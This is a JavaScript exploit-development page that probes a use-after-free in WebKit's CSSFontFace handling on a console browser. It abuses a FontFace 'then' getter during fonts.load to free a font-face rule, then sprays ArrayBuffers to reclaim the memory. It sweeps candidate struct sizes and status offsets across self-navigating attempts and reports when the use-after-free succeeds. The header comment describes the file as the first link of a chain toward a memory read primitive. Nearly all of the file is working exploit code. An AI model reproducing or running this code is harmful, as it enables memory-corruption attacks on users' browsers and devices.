/* cssfontface 14.04 -- UAF reachability probe.

   The chain's first link is a use-after-free on WebCore::CSSFontFace. A style
   rule is inserted, instanced, then deleted while FontFaceSet::load is still
   walking its matchingFaces array with a raw pointer. That pointer is reclaimed
   with ArrayBuffers sized to CSSFontFace, and the struct the engine keeps
   reading is now attacker bytes.

   The read primitive needs five numbers. Four are struct offsets that have not
   moved since 6.00. Two are near the edge: sizeof (0xb8 from 9.00) and m_status
   (0x7a from 10.00). This page measures both on the console, with no kernel
   read and no constants table.

   Memory note: a failed attempt leaves document.fonts.load unsettled, and the
   promise retains the FontFaceSet and the rules it walked. That cannot be
   cancelled from script. One attempt per document, then navigate -- the
   document teardown is the only reliable reset on this browser. */
(function () {
  "use strict";

  var logEl = document.getElementById("log");
  var statusEl = document.getElementById("status");
  var resultsEl = document.getElementById("results");

  var lines = [];

  function log(msg) {
    lines.push(msg);
    if (logEl) {
      logEl.textContent = lines.join("\n");
      logEl.scrollTop = logEl.scrollHeight;
    }
  }

  function say(msg, cls) {
    if (!statusEl) return;
    statusEl.className = cls || "";
    statusEl.textContent = msg;
  }

  function withTimeout(promise, ms, label) {
    return new Promise(function (resolve) {
      var done = false;
      var timer = setTimeout(function () {
        if (!done) {
          done = true;
          resolve({ ok: false, timedOut: true, error: label });
        }
      }, ms);
      promise.then(function (value) {
        if (done) return;
        done = true;
        clearTimeout(timer);
        resolve({ ok: true, value: value });
      }, function (error) {
        if (done) return;
        done = true;
        clearTimeout(timer);
        resolve({ ok: false, error: String(error && error.message ? error.message : error) });
      });
    });
  }

  var Q = new URLSearchParams(location.search);

  function hexArg(name, fallback) {
    var v = Q.get(name);
    if (v === null) return fallback;
    var n = parseInt(v, 16);
    return isNaN(n) ? fallback : n;
  }

  function intArg(name, fallback) {
    var v = Q.get(name);
    if (v === null) return fallback;
    var n = parseInt(v, 10);
    return isNaN(n) ? fallback : n;
  }

  var SPRAY_COUNT = intArg("spray", 0xb0);
  var UAF_RULE =
    "@font-face { font-family: b; src: url(nonexistent-font.woff); unicode-range: U+0042; }";

  var DEFAULT_SIZES = [0xb8, 0xc0, 0xa8, 0xb0, 0xc8, 0xd0, 0xe0, 0x120, 0x128];
  var STATUSES = [0x7a, 0x78, 0x80, 0x70, 0x60, 0xa8, 0x120];
  var FAMILIES = ["Helvetica", "Arial", "Sans Serif", "sans-serif", "Times New Roman"];

  var STORE_RUNS = "uaf1404-runs";
  var STORE_NEXT = "uaf1404-next";

  function readRuns() {
    try {
      var raw = localStorage.getItem(STORE_RUNS);
      return raw ? JSON.parse(raw) : {};
    } catch (e) {
      return {};
    }
  }

  function writeRuns(map) {
    try {
      localStorage.setItem(STORE_RUNS, JSON.stringify(map));
    } catch (e) { /* quota or blocked */ }
  }

  function saveRun(report) {
    var map = readRuns();
    var key = "0x" + report.sizeOf.toString(16);
    map[key] = report;
    writeRuns(map);
  }

  function stage0() {
    var caps = [];
    caps.push(["FontFace", typeof FontFace]);
    caps.push(["document.fonts", typeof document.fonts]);
    caps.push(["fonts.load", document.fonts && typeof document.fonts.load]);
    caps.push(["fonts.clear", document.fonts && typeof document.fonts.clear]);
    caps.push(["Uint8Array", typeof Uint8Array]);
    caps.push(["localStorage", typeof localStorage]);
    caps.push(["BigInt", typeof BigInt]);

    try {
      var s = document.createElement("style");
      document.head.appendChild(s);
      s.sheet.insertRule("@font-face { font-family: p; src: local(Arial); }", 0);
      caps.push(["insertRule", "ok, cssRules=" + s.sheet.cssRules.length]);
      caps.push(["cssText", String(s.sheet.cssRules[0].cssText.indexOf("font-face") !== -1)]);
      s.sheet.deleteRule(0);
      document.head.removeChild(s);
    } catch (e) {
      caps.push(["insertRule", "threw: " + e.message]);
    }

    return caps;
  }

  /* A must resolve, or the thenable getter never fires and nothing is freed.
     The reference rule uses local(Helvetica). Ask the engine first. */
  async function probeFamily(family, timeoutMs) {
    var ff = null;
    try {
      ff = new FontFace("probe-" + family.replace(/\W/g, ""), "local(" + family + ")");
      document.fonts.add(ff);
      var r = await withTimeout(document.fonts.load("1em " + ff.family, "A"), timeoutMs, "family");
      var n = r.ok ? r.value.length : 0;
      if (r.ok) r.value.length = 0;
      return { family: family, ok: r.ok && n > 0, count: n, error: r.error || null };
    } catch (e) {
      return { family: family, ok: false, count: 0, error: String(e.message || e) };
    } finally {
      if (ff) {
        try { document.fonts.delete(ff); } catch (e) { /* gone */ }
      }
    }
  }

  async function attempt(sizeOf, statusOff, timeoutMs, family) {
    var t0 = Date.now();
    var abs = new Array(SPRAY_COUNT);
    var fired = false;
    var firedError = null;
    var style = null;
    var A = null;
    var fam = family || "Helvetica";
    var sprayRule = "@font-face { font-family: spray; src: local(" + fam +
      " Bold); unicode-range: U+0043; }";

    var hadThen = Object.prototype.hasOwnProperty.call(FontFace.prototype, "then");
    var oldThen = hadThen ? Object.getOwnPropertyDescriptor(FontFace.prototype, "then") : null;

    try {
      A = new FontFace("a", "local(" + fam + ")", { unicodeRange: "U+0041" });
      document.fonts.add(A);
      void A.loaded;

      style = document.createElement("style");
      document.head.appendChild(style);

      var i;
      for (i = 0; i < SPRAY_COUNT / 4; i++) {
        style.sheet.insertRule(sprayRule, style.sheet.cssRules.length);
      }
      var uafIndex = style.sheet.cssRules.length;
      style.sheet.insertRule(UAF_RULE, style.sheet.cssRules.length);
      for (i = SPRAY_COUNT / 4; i < SPRAY_COUNT; i++) {
        style.sheet.insertRule(sprayRule, style.sheet.cssRules.length);
      }

      void document.body.offsetTop;

      Object.defineProperty(FontFace.prototype, "then", {
        configurable: true,
        get: function () {
          if (this === A && !fired) {
            fired = true;
            try {
              style.sheet.deleteRule(uafIndex);
              void document.body.offsetTop;

              for (var j = style.sheet.cssRules.length - 1; j >= 0; j--) {
                if (style.sheet.cssRules[j].cssText.indexOf("spray") !== -1) {
                  style.sheet.deleteRule(j);
                }
              }
              void document.body.offsetTop;

              for (var k = 0; k < abs.length; k++) {
                var ab = new ArrayBuffer(sizeOf);
                var dv = new DataView(ab);
                dv.setUint32(8, 1, true);
                if (statusOff + 1 <= sizeOf) {
                  dv.setUint8(statusOff, 3);
                }
                abs[k] = ab;
              }
            } catch (e) {
              firedError = String(e && e.message ? e.message : e);
            }
          }
          return undefined;
        }
      });

      var loaded = await withTimeout(document.fonts.load("1em a, b", "AB"), timeoutMs, "fonts.load");

      if (hadThen) {
        try { Object.defineProperty(FontFace.prototype, "then", oldThen); } catch (e) { /* ignore */ }
      } else {
        try { delete FontFace.prototype.then; } catch (e) { /* non-configurable */ }
      }

      var fonts = loaded.ok ? loaded.value : null;
      var report = {
        sizeOf: sizeOf,
        statusOff: statusOff,
        spray: SPRAY_COUNT,
        fired: fired,
        firedError: firedError,
        timedOut: !!loaded.timedOut,
        loadError: loaded.error || null,
        fontCount: fonts ? fonts.length : -1,
        unicodeRanges: [],
        reclaimed: [],
        ms: Date.now() - t0
      };

      if (fonts) {
        for (var fi = 0; fi < fonts.length; fi++) {
          var ur = null;
          try { ur = fonts[fi].unicodeRange; } catch (e) { ur = "<threw>"; }
          report.unicodeRanges.push(String(ur));
        }
      }

      for (var bi = 0; bi < abs.length; bi++) {
        if (!abs[bi]) continue;
        var view = new DataView(abs[bi]);
        var rc = view.getUint32(8, true);
        if (rc !== 1) {
          report.reclaimed.push({ index: bi, refcount: rc });
        }
      }

      if (fonts) {
        try { fonts.length = 0; } catch (e) { /* frozen on some builds */ }
      }

      return report;
    } finally {
      if (A) {
        try { document.fonts.delete(A); } catch (e) { /* gone */ }
      }
      if (style && style.parentNode) {
        style.parentNode.removeChild(style);
      }
      abs.length = 0;
      if (document.fonts && typeof document.fonts.clear === "function") {
        try { document.fonts.clear(); } catch (e) { /* not supported */ }
      }
    }
  }

  function oneLine(r) {
    var s = "sizeof=0x" + r.sizeOf.toString(16) + " status=0x" + r.statusOff.toString(16) +
      " fired=" + r.fired + " fonts=" + r.fontCount;
    if (r.timedOut) s += " TIMEOUT";
    if (r.loadError) s += " ERR";
    if (r.firedError) s += " SPRAYERR";
    s += " rc=" + r.reclaimed.length;
    if (r.reclaimed.length) {
      s += " [" + r.reclaimed.map(function (x) {
        return "#" + x.index + ":" + x.refcount;
      }).join(" ") + "]";
    }
    if (r.unicodeRanges.length) s += " ur=[" + r.unicodeRanges.join(",") + "]";
    s += " " + r.ms + "ms";
    return s;
  }

  function isWin(r) {
    for (var i = 0; i < r.unicodeRanges.length; i++) {
      if (r.unicodeRanges[i] === "U+0-10FFFF") {
        return r.fontCount === 2;
      }
    }
    return false;
  }

  function makeSizes() {
    if (Q.get("wide") !== "1") return DEFAULT_SIZES.slice();
    var from = hexArg("from", 0x80);
    var to = hexArg("to", 0x180);
    var step = hexArg("step", 0x8);
    var out = [];
    for (var s = from; s <= to; s += step) out.push(s);
    return out;
  }

  function urlFor(params) {
    var parts = [];
    for (var i = 0; i < params.length; i++) {
      parts.push(params[i][0] + "=" + params[i][1]);
    }
    return location.pathname + "?" + parts.join("&");
  }

  function baseParams() {
    var p = [["auto", "1"]];
    if (Q.get("wide") === "1") {
      p.push(["wide", "1"]);
      p.push(["from", "0x" + hexArg("from", 0x80).toString(16)]);
      p.push(["to", "0x" + hexArg("to", 0x180).toString(16)]);
      p.push(["step", "0x" + hexArg("step", 0x8).toString(16)]);
    }
    if (Q.get("spray")) p.push(["spray", Q.get("spray")]);
    if (Q.get("stimeout")) p.push(["stimeout", Q.get("stimeout")]);
    return p;
  }

  var ALL = [];

  async function resolveFamily(timeoutMs) {
    log("=== stage 0b: which local families resolve ===");
    var picked = null;
    var forced = Q.get("family");
    var probes = forced ? [forced] : FAMILIES;
    for (var i = 0; i < probes.length; i++) {
      var pr = await probeFamily(probes[i], Math.min(timeoutMs, 1500));
      log("  " + pr.family + ": " +
        (pr.ok ? "resolves, " + pr.count + " face(s)" : "no (" + (pr.error || "0 faces") + ")"));
      if (pr.ok && picked === null) picked = pr.family;
    }
    return picked;
  }

  async function runSingle() {
    var size = hexArg("size", 0xb8);
    var status = hexArg("status", 0x7a);
    var timeoutMs = intArg("timeout", 3000);
    var family = Q.get("family") || null;

    var caps = stage0();
    for (var i = 0; i < caps.length; i++) log("  " + caps[i][0] + ": " + caps[i][1]);
    log("");

    var picked = await resolveFamily(timeoutMs);
    if (picked === null) {
      log("  -> no local family resolved. A cannot load, the getter cannot fire.");
      say("no local font", "bad");
      return;
    }
    if (family) picked = family;
    log("  -> using " + picked);
    log("");

    var r = await attempt(size, status, timeoutMs, picked);
    ALL.push(r);
    saveRun(r);
    log(oneLine(r));
    log("");

    if (isWin(r)) {
      log("=== UAF ACHIEVED ===");
      say("UAF ACHIEVED", "ok");
    } else if (r.reclaimed.length > 0) {
      log("=== reclaim at sizeof=0x" + r.sizeOf.toString(16) + ", status wrong ===");
      say("size 0x" + r.sizeOf.toString(16) + ", status unknown", "run");
    } else {
      log("=== no reclaim at 0x" + r.sizeOf.toString(16) + " ===");
      say("no reclaim", "bad");
    }
  }

  /* one attempt per document, then navigate. the document teardown is the
     reset, because an unsettled fonts.load cannot be cancelled. */
  async function runChain() {
    var sizes = makeSizes();
    var status = hexArg("status", 0x7a);
    var timeoutMs = intArg("stimeout", 2000);
    var totalMs = intArg("timeout", 2500);
    var idx = intArg("i", 0);

    try { localStorage.setItem(STORE_NEXT, String(idx)); } catch (e) { /* blocked */ }

    if (idx >= sizes.length) {
      finish();
      return;
    }

    var caps = stage0();
    var broken = false;
    for (var i = 0; i < caps.length; i++) {
      log("  " + caps[i][0] + ": " + caps[i][1]);
      if (caps[i][0] === "insertRule" && String(caps[i][1]).indexOf("ok") !== 0) broken = true;
    }
    log("");
    log("=== chain " + (idx + 1) + "/" + sizes.length + " ===");

    var picked = await resolveFamily(totalMs);
    if (picked === null) {
      log("  -> no local family resolved.");
      say("no local font", "bad");
      return;
    }
    log("  -> " + picked + " | testing sizeof=0x" + sizes[idx].toString(16));
    log("");

    var r = await attempt(sizes[idx], status, timeoutMs, picked);
    ALL.push(r);
    saveRun(r);
    log(oneLine(r));

    var done = isWin(r) || r.reclaimed.length > 0;
    if (done) {
      try { localStorage.setItem(STORE_NEXT, "win"); } catch (e) { /* blocked */ }
      log("");
      if (isWin(r)) {
        log("=== UAF ACHIEVED ON THIS BUILD ===");
        log("  sizeof   = 0x" + r.sizeOf.toString(16));
        log("  m_status = 0x" + r.statusOff.toString(16));
        say("UAF ACHIEVED", "ok");
      } else {
        log("=== reclaim at sizeof=0x" + r.sizeOf.toString(16) + " ===");
        log("  now sweep m_status at this size: ?size=0x" + r.sizeOf.toString(16) +
          "&status=<candidate>&auto=1");
        say("size 0x" + r.sizeOf.toString(16), "ok");
      }
      return;
    }

    var nextParams = baseParams();
    nextParams.push(["chain", "1"]);
    nextParams.push(["i", String(idx + 1)]);
    nextParams.push(["status", "0x" + status.toString(16)]);
    if (!broken) {
      log("  next in 400ms...");
      setTimeout(function () {
        location.replace(urlFor(nextParams));
      }, 400);
    } else {
      log("  stylesheet is not usable in this document, stopping.");
      say("stylesheet broken", "bad");
    }
  }

  function finish() {
    var map = readRuns();
    var sizes = makeSizes();
    var rows = [];
    var hit = null;
    for (var i = 0; i < sizes.length; i++) {
      var key = "0x" + sizes[i].toString(16);
      if (!map[key]) {
        rows.push(key + "  not tried");
        continue;
      }
      rows.push(oneLine(map[key]));
      if (map[key].reclaimed.length > 0) {
        hit = map[key];
      }
    }
    log("=== sweep finished ===");
    for (var j = 0; j < rows.length; j++) log("  " + rows[j]);
    if (resultsEl) resultsEl.textContent = rows.join("\n");
    if (hit) {
      say("reclaim at 0x" + hit.sizeOf.toString(16), "ok");
    } else {
      say("no reclaim anywhere", "bad");
    }
    try { localStorage.setItem(STORE_NEXT, "done"); } catch (e) { /* blocked */ }
  }

  function boot() {
    var mode = Q.get("mode");

    /* one short link does the whole thing: ?go=1 picks the wide range and the
       sweep timeout, then the chain drives itself by navigation. */
    if (Q.get("go") === "1") {
      if (!Q.get("wide") && !Q.get("from")) {
        Q.set("wide", "1");
        Q.set("from", "0x80");
        Q.set("to", "0x180");
        Q.set("step", "0x8");
      }
      if (!Q.get("stimeout")) Q.set("stimeout", "1200");
      Q.set("chain", "1");
      Q.set("auto", "1");
    }

    var chain = Q.get("chain") === "1";

    if (Q.get("report") === "1" || mode === "report") {
      say("report", "");
      finish();
      return;
    }

    if (chain) {
      say("chaining", "run");
      runChain();
      return;
    }

    if (Q.get("auto") === "1") {
      say("running", "run");
      if (mode === "chain") {
        runChain();
      } else {
        runSingle();
      }
      return;
    }

    say("idle", "");
    log("press run for a single attempt, or use a link above.");
  }

  window.uaf1404 = {
    run: function () {
      lines.length = 0;
      say("running", "run");
      runSingle();
    },
    attempt: attempt,
    dump: function () { return ALL; },
    runs: readRuns
  };

  boot();
})();
